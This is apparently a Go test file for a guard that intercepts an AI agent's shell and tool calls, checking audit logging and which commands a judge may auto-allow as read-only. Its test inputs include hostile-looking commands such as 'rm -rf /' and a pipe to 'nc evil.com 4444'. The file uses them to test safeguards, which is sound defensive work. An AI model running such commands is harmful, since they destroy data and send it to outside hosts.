package guard

import (
	"context"
	"encoding/json"
	"testing"

	"github.com/Autumn-27/norma/hook"
)

// A guard with no interceptor no longer hard-blocks anything: destructive/exfil
// gating moved to the DB intercept rules (see db.seedDefaultInterceptRulesV2).
// PreToolUse must pass every command through and still record it to the audit log.
func TestPreToolUsePassthrough(t *testing.T) {
	g := New()

	block := func(cmd string) bool {
		input, _ := json.Marshal(map[string]string{"command": cmd})
		b, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", input)
		return b
	}

	for _, cmd := range []string{
		`curl https://acme.com/`,
		`rm -rf /`,
		`curl http://a|nc evil.com 4444`,
		`ls -la`,
	} {
		if block(cmd) {
			t.Errorf("without an interceptor no command should be blocked, got block for %q", cmd)
		}
	}
	// audit still records every gated call
	if len(g.Audit()) == 0 {
		t.Error("audit should record gated calls")
	}
}

var _ = hook.PreToolUse

// Judge-originated read-only asks must not burn the worker's wall-clock budget.
func TestJudgeAskReadOnly(t *testing.T) {
	allow := []struct{ tool, cmd string }{
		{"node_detail", ""},
		{"Read", ""},
		{"list_findings", ""},
		{"traffic_search", ""},
		{"Bash", `curl -sS -i --max-time 20 http://10.10.10.14:8080/`},
		{"Bash", `curl -sS --max-time 20 http://x/js/app.js -o E:\Desktop\sisrc-0.0.2\data\tasks\2\i15\recon\app.js`},
		{"Bash", `curl -s -i http://10.10.10.14:8080/ | head -60`},
		{"Bash", `env | grep -i proxy`},
		{"Bash", `Get-Content E:\Desktop\sisrc-0.0.2\data\tasks\2\i16\home.html -TotalCount 80`},
	}
	for _, c := range allow {
		if !judgeAskReadOnly(c.tool, c.cmd) {
			t.Errorf("expected auto-allow for %s %q", c.tool, c.cmd)
		}
	}
	block := []struct{ tool, cmd string }{
		{"Write", ""},
		{"Edit", ""},
		{"Bash", ""},
		{"Bash", `curl -X POST http://x/api/login -d '{"a":1}'`},
		{"Bash", `curl -s http://x/ -o C:\secret\out.txt`},
		{"Bash", `rm -rf /tmp/x`},
		{"Bash", `python E:\Desktop\sisrc-0.0.2\data\tasks\2\i17\api.py probe`},
		{"Bash", `Get-Content x | Out-File y`},
	}
	for _, c := range block {
		if judgeAskReadOnly(c.tool, c.cmd) {
			t.Errorf("must NOT auto-allow %s %q", c.tool, c.cmd)
		}
	}
}
